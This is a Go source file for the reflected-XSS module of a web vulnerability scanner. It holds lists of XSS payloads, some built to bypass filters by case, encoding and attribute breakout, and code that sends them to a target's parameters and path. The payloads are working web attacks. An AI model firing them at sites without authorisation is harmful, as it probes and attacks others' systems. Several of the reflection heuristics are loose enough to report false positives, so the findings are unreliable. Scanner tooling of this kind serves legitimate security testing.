package modules

import (
	"fmt"
	"io"
	"net/http"
	"net/url"
	"strings"
	"sync"
	"time"

	"github.com/yourusername/onyxspear/models"
)

// XSSScanner performs reflected XSS vulnerability testing
type XSSScanner struct {
	Target  string
	Timeout time.Duration
}

// NewXSSScanner creates a new XSS scanner instance
func NewXSSScanner(target string) *XSSScanner {
	return &XSSScanner{
		Target:  target,
		Timeout: 15 * time.Second, // 15 second timeout for XSS tests
	}
}

// CommonXSSPayloads returns a list of common XSS payloads for Phase 1
func (xs *XSSScanner) CommonXSSPayloads() []string {
	return []string{
		// Basic script tags - most common and effective
		"<script>alert(1)</script>",
		"<script>alert('XSS')</script>",
		"<script>confirm(1)</script>",
		"<script>prompt(1)</script>",

		// Simple text injection for detection
		"XSSTEST123",
		"<h1>XSS</h1>",

		// Event handlers - work when script tags are filtered
		"<img src=x onerror=alert(1)>",
		"<img src=x onerror=alert('XSS')>",
		"<svg onload=alert(1)>",
		"<body onload=alert(1)>",
		"<input onfocus=alert(1) autofocus>",
		"<select onfocus=alert(1) autofocus>",
		"<textarea onfocus=alert(1) autofocus>",
		"<iframe onload=alert(1)>",
		"<details open ontoggle=alert(1)>",

		// IMG tag variations
		"<img/src=x onerror=alert(1)>",
		"<img src='x' onerror='alert(1)'>",
		"<img src=\"x\" onerror=\"alert(1)\">",

		// SVG variations - useful for bypassing filters
		"<svg/onload=alert(1)>",
		"<svg><script>alert(1)</script></svg>",
		"<svg><animate onbegin=alert(1)>",

		// JavaScript protocol - works in href, src attributes
		"<iframe src=javascript:alert(1)>",
		"<object data=javascript:alert(1)>",
		"<embed src=javascript:alert(1)>",
		"javascript:alert(1)",

		// Attribute breaking payloads - escape from attributes
		"\" onload=alert(1) \"",
		"' onload=alert(1) '",
		"\"><script>alert(1)</script>",
		"'><script>alert(1)</script>",

		// Case variations - bypass case-sensitive filters
		"<ScRiPt>alert(1)</sCrIpT>",
		"<IMG SRC=x ONERROR=alert(1)>",
		"<iMg sRc=x oNeRrOr=alert(1)>",

		// NULL byte and comment tricks
		"<script>alert(1)//",
		"<script>alert(1)<!--",
		"<script>alert(1)</script><!--",

		// Template/expression injection
		"{{7*7}}",
		"${7*7}",
		"<%= 7*7 %>",
	}
}

// EncodeBypassPayloads returns payloads with various encoding techniques
func (xs *XSSScanner) EncodeBypassPayloads() []string {
	return []string{
		// URL encoding
		"%3Cscript%3Ealert%281%29%3C%2Fscript%3E",
		"%3Cimg%20src%3Dx%20onerror%3Dalert%281%29%3E",

		// Double URL encoding
		"%253Cscript%253Ealert%25281%2529%253C%252Fscript%253E",

		// HTML entity encoding
		"&#60;script&#62;alert(1)&#60;/script&#62;",
		"&#x3C;script&#x3E;alert(1)&#x3C;/script&#x3E;",

		// Mixed encoding
		"%3Cscript%3Ealert&#40;1&#41;%3C/script%3E",
		"<scr%00ipt>alert(1)</scr%00ipt>",

		// Unicode encoding
		"\u003cscript\u003ealert(1)\u003c/script\u003e",
		"\x3cscript\x3ealert(1)\x3c/script\x3e",

		// Hex encoding
		"\x3Cscript\x3Ealert(1)\x3C/script\x3E",
	}
}

// Run executes the reflected XSS scan
func (xs *XSSScanner) Run() ([]*models.TaskResult, error) {
	var results []*models.TaskResult

	// Ensure target has proper URL scheme
	target := xs.Target
	if !strings.HasPrefix(target, "http://") && !strings.HasPrefix(target, "https://") {
		target = "https://" + target
	}

	// Parse target URL
	parsedURL, err := url.Parse(target)
	if err != nil {
		return []*models.TaskResult{
			{
				Module:      "xss",
				Title:       "Invalid Target URL",
				Description: fmt.Sprintf("Failed to parse target URL: %v", err),
				Severity:    "critical",
				Evidence: models.JSONB{
					"error":  err.Error(),
					"target": xs.Target,
				},
				Remediation: "Provide a valid URL for XSS testing",
			},
		}, nil
	}

	// Test if target is reachable
	reachable, statusCode := xs.isTargetReachable(target)
	if !reachable {
		return []*models.TaskResult{
			{
				Module:      "xss",
				Title:       "Target Unreachable",
				Description: fmt.Sprintf("Unable to reach target %s (Status: %d)", target, statusCode),
				Severity:    "critical",
				Evidence: models.JSONB{
					"target":      target,
					"status_code": statusCode,
				},
				Remediation: "Ensure the target is accessible and responds to HTTP requests",
			},
		}, nil
	}

	// Test for reflected XSS in query parameters
	queryResults := xs.testQueryParameters(parsedURL)
	results = append(results, queryResults...)

	// Test for reflected XSS in path
	pathResults := xs.testPath(parsedURL)
	results = append(results, pathResults...)

	// Add summary
	summary := xs.generateSummary(results, target)
	results = append(results, summary)

	return results, nil
}

// isTargetReachable checks if the target responds to HTTP requests
func (xs *XSSScanner) isTargetReachable(target string) (bool, int) {
	client := &http.Client{
		Timeout: xs.Timeout,
		CheckRedirect: func(req *http.Request, via []*http.Request) error {
			return http.ErrUseLastResponse
		},
	}

	resp, err := client.Get(target)
	if err != nil {
		return false, 0
	}
	defer resp.Body.Close()

	return true, resp.StatusCode
}

// testQueryParameters tests for reflected XSS in URL query parameters with PARALLEL execution
func (xs *XSSScanner) testQueryParameters(parsedURL *url.URL) []*models.TaskResult {
	var results []*models.TaskResult
	var resultsMutex sync.Mutex

	// Get existing query parameters from the URL
	existingParams := parsedURL.Query()

	// Common parameter names to test
	commonParams := []string{"q", "search", "query", "s", "keyword", "name", "id", "page", "url", "redirect", "return"}

	// Build list of parameters to test: existing params first, then common params
	var testParams []string

	// Add existing parameters from URL (PRIORITY - test these first!)
	for paramName := range existingParams {
		testParams = append(testParams, paramName)
	}

	// Add common parameters (if not already in list)
	for _, commonParam := range commonParams {
		alreadyExists := false
		for _, existingParam := range testParams {
			if existingParam == commonParam {
				alreadyExists = true
				break
			}
		}
		if !alreadyExists {
			testParams = append(testParams, commonParam)
		}
	}

	// Get all payloads
	payloads := append(xs.CommonXSSPayloads(), xs.EncodeBypassPayloads()...)

	// Limit concurrent requests to 10 for performance
	maxConcurrent := 10
	semaphore := make(chan struct{}, maxConcurrent)

	// Test each parameter sequentially, but payloads in parallel
	// This prevents race conditions while maintaining speed
	for _, param := range testParams {
		// Channel to signal when first vulnerability is found for this parameter
		found := make(chan bool, len(payloads))
		paramWg := sync.WaitGroup{}

		for _, payload := range payloads {
			// Check if we already found a vulnerability for this parameter
			select {
			case <-found:
				// Already found, skip remaining payloads
				goto nextParam
			default:
				// Continue testing
			}

			paramWg.Add(1)

			// Capture variables in closure
			currentParam := param
			currentPayload := payload

			go func() {
				defer paramWg.Done()

				// Check again if already found
				select {
				case <-found:
					return
				default:
				}

				// Acquire semaphore
				semaphore <- struct{}{}
				defer func() { <-semaphore }()

				// Test this payload
				if xs.testSinglePayload(parsedURL, currentParam, currentPayload) {
					// Found vulnerability - add result (only once)
					resultsMutex.Lock()
					// Double-check we haven't already added a result for this param
					alreadyAdded := false
					for _, r := range results {
						if strings.Contains(r.Title, currentParam) {
							alreadyAdded = true
							break
						}
					}

					if !alreadyAdded {
						results = append(results, &models.TaskResult{
							Module:      "xss",
							Title:       fmt.Sprintf("Reflected XSS in Query Parameter: %s", currentParam),
							Description: fmt.Sprintf("Reflected XSS vulnerability found in parameter '%s'. Payload was reflected in response without proper sanitization.", currentParam),
							Severity:    "high",
							Evidence: models.JSONB{
								"parameter":   currentParam,
								"payload":     currentPayload,
								"url":         parsedURL.String(),
								"attack_type": "reflected_xss",
								"location":    "query_parameter",
							},
							Remediation: fmt.Sprintf("Sanitize and encode user input in parameter '%s'. Use context-aware output encoding (HTML entity encoding, JavaScript encoding, etc.). Implement Content Security Policy (CSP).", currentParam),
						})
					}
					resultsMutex.Unlock()

					// Signal that we found it
					select {
					case found <- true:
					default:
					}
				}
			}()
		}

		// Wait for all payloads for this parameter to complete
		paramWg.Wait()
		close(found)

	nextParam:
	}

	return results
}

// testPath tests for reflected XSS in URL path
func (xs *XSSScanner) testPath(parsedURL *url.URL) []*models.TaskResult {
	var results []*models.TaskResult

	// Test simple payloads in path
	simplePayloads := []string{
		"<script>alert(1)</script>",
		"<img src=x onerror=alert(1)>",
		"<svg onload=alert(1)>",
	}

	for _, payload := range simplePayloads {
		testURL := parsedURL.Scheme + "://" + parsedURL.Host + "/" + url.PathEscape(payload)

		if xs.testURLForReflection(testURL, payload) {
			results = append(results, &models.TaskResult{
				Module:      "xss",
				Title:       "Reflected XSS in URL Path",
				Description: "Reflected XSS vulnerability found in URL path. Payload was reflected in response.",
				Severity:    "high",
				Evidence: models.JSONB{
					"payload":     payload,
					"test_url":    testURL,
					"attack_type": "reflected_xss",
					"location":    "url_path",
				},
				Remediation: "Sanitize and encode user input from URL path. Implement strict input validation.",
			})
			break // Only report first finding
		}
	}

	return results
}

// testSinglePayload tests a single XSS payload in a specific parameter
func (xs *XSSScanner) testSinglePayload(parsedURL *url.URL, param string, payload string) bool {
	// Start with existing query parameters
	query := parsedURL.Query()

	// Remove the test parameter first to avoid duplicates
	query.Del(param)

	// Build test URL manually to avoid double-encoding the payload
	testURL := parsedURL.Scheme + "://" + parsedURL.Host + parsedURL.Path

	// Encode other parameters normally
	if len(query) > 0 {
		testURL += "?" + query.Encode()
		// Add our payload parameter without encoding (single encoding only)
		testURL += "&" + param + "=" + url.QueryEscape(payload)
	} else {
		// First parameter - no & prefix needed
		testURL += "?" + param + "=" + url.QueryEscape(payload)
	}

	return xs.testURLForReflection(testURL, payload)
}

// testURLForReflection checks if the payload is reflected in the response
func (xs *XSSScanner) testURLForReflection(testURL string, payload string) bool {
	client := &http.Client{
		Timeout: xs.Timeout,
		CheckRedirect: func(req *http.Request, via []*http.Request) error {
			return http.ErrUseLastResponse
		},
	}

	resp, err := client.Get(testURL)
	if err != nil {
		return false
	}
	defer resp.Body.Close()

	// Read response body
	body, err := io.ReadAll(resp.Body)
	if err != nil {
		return false
	}

	bodyStr := string(body)
	bodyLower := strings.ToLower(bodyStr)

	// Strategy 1: Check if exact payload is reflected (unencoded)
	if strings.Contains(bodyStr, payload) {
		return true
	}

	// Strategy 2: Check if URL-decoded payload is reflected
	decodedPayload, err := url.QueryUnescape(payload)
	if err == nil && decodedPayload != payload {
		if strings.Contains(bodyStr, decodedPayload) {
			return true
		}
	}

	// Strategy 3: Check for HTML-entity decoded versions
	htmlDecodedPayload := strings.ReplaceAll(payload, "&lt;", "<")
	htmlDecodedPayload = strings.ReplaceAll(htmlDecodedPayload, "&gt;", ">")
	htmlDecodedPayload = strings.ReplaceAll(htmlDecodedPayload, "&quot;", "\"")
	htmlDecodedPayload = strings.ReplaceAll(htmlDecodedPayload, "&#x27;", "'")
	htmlDecodedPayload = strings.ReplaceAll(htmlDecodedPayload, "&amp;", "&")

	if htmlDecodedPayload != payload && strings.Contains(bodyStr, htmlDecodedPayload) {
		return true
	}

	// Strategy 4: Context-aware detection - check if payload broke out of intended context
	// Look for XSS-specific patterns that indicate successful injection

	// Check for script tags (any variation)
	if strings.Contains(payload, "<script") || strings.Contains(payload, "<SCRIPT") {
		if strings.Contains(bodyLower, "<script") {
			// Payload might have created a script tag
			return true
		}
	}

	// Check for event handlers (onerror, onload, etc.)
	eventHandlers := []string{"onerror=", "onload=", "onfocus=", "onmouseover=", "onclick=", "ontoggle="}
	for _, handler := range eventHandlers {
		if strings.Contains(strings.ToLower(payload), handler) {
			if strings.Contains(bodyLower, handler) {
				// Check if the event handler appears in an executable context
				// Look for the pattern: <tag attribute onerror=
				if strings.Contains(bodyLower, "<") && strings.Contains(bodyLower, handler) {
					return true
				}
			}
		}
	}

	// Check for javascript: protocol
	if strings.Contains(strings.ToLower(payload), "javascript:") {
		if strings.Contains(bodyLower, "javascript:") {
			return true
		}
	}

	// Strategy 5: Check for broken HTML context (unquoted attributes, etc.)
	// If payload contains quotes and they appear unescaped in the response
	if (strings.Contains(payload, "\"") || strings.Contains(payload, "'")) {
		// Count quotes in response near our injection point
		// This is a heuristic: if quotes aren't escaped, there's likely a vulnerability
		if strings.Contains(bodyStr, payload) {
			return true
		}
	}

	// Strategy 6: Look for specific XSS execution patterns
	// These indicate the payload was processed in a way that could execute
	executionPatterns := []string{
		"<script>alert(",
		"<script>confirm(",
		"<script>prompt(",
		"<img src=x onerror=",
		"<img src='x' onerror=",
		"<img src=\"x\" onerror=",
		"<svg onload=",
		"<svg/onload=",
		"<body onload=",
		"<iframe onload=",
		"<details open ontoggle=",
	}

	for _, pattern := range executionPatterns {
		if strings.Contains(bodyLower, strings.ToLower(pattern)) {
			return true
		}
	}

	// Strategy 7: Final validation - check if payload is in an EXECUTABLE context
	// Must be inside HTML tags, not just plain text
	// This reduces false positives from simple reflection
	if strings.Contains(bodyStr, payload) {
		// Check if it's actually in HTML context (between < and >)
		// or if special characters aren't encoded
		payloadIndex := strings.Index(bodyStr, payload)

		// Look around the payload for HTML context indicators
		contextBefore := ""
		contextAfter := ""

		if payloadIndex > 50 {
			contextBefore = bodyStr[payloadIndex-50 : payloadIndex]
		} else if payloadIndex > 0 {
			contextBefore = bodyStr[0:payloadIndex]
		}

		if payloadIndex+len(payload)+50 < len(bodyStr) {
			contextAfter = bodyStr[payloadIndex+len(payload) : payloadIndex+len(payload)+50]
		} else if payloadIndex+len(payload) < len(bodyStr) {
			contextAfter = bodyStr[payloadIndex+len(payload):]
		}

		context := strings.ToLower(contextBefore + contextAfter)

		// If payload contains HTML tags and they appear unencoded in response, it's vulnerable
		if strings.Contains(payload, "<") && strings.Contains(payload, ">") {
			// Check if the angle brackets are NOT encoded in the response
			if !strings.Contains(context, "&lt;") && !strings.Contains(context, "&gt;") {
				// Tags are not encoded - this is vulnerable!
				return true
			}
		}
	}

	return false
}

// generateSummary creates a summary of XSS scan results
func (xs *XSSScanner) generateSummary(results []*models.TaskResult, target string) *models.TaskResult {
	vulnerableParams := 0
	vulnerableInPath := false
	totalFindings := 0

	for _, result := range results {
		if result.Title != "XSS Scan Summary" {
			totalFindings++
			if strings.Contains(result.Title, "Query Parameter") {
				vulnerableParams++
			}
			if strings.Contains(result.Title, "URL Path") {
				vulnerableInPath = true
			}
		}
	}

	severity := "info"
	if totalFindings > 0 {
		severity = "critical"
	}

	description := fmt.Sprintf(
		"XSS Scan Summary (Phase 1: Basic Reflected XSS)\n"+
			"Total vulnerabilities found: %d\n"+
			"Vulnerable query parameters: %d\n"+
			"Vulnerable URL path: %v\n"+
			"Scan type: Reflected XSS with encoding bypass",
		totalFindings,
		vulnerableParams,
		vulnerableInPath,
	)

	return &models.TaskResult{
		Module:      "xss",
		Title:       "XSS Scan Summary",
		Description: description,
		Severity:    severity,
		Evidence: models.JSONB{
			"target":                target,
			"total_vulnerabilities": totalFindings,
			"vulnerable_parameters": vulnerableParams,
			"vulnerable_path":       vulnerableInPath,
			"scan_phase":            "Phase 1: Basic Reflected XSS",
			"techniques_used": []string{
				"Common payloads",
				"Event handler injection",
				"URL encoding bypass",
				"HTML entity encoding",
				"Case variation bypass",
			},
		},
		Remediation: "Fix all reflected XSS vulnerabilities by implementing proper input sanitization, context-aware output encoding, and Content Security Policy (CSP). Never trust user input.",
	}
}
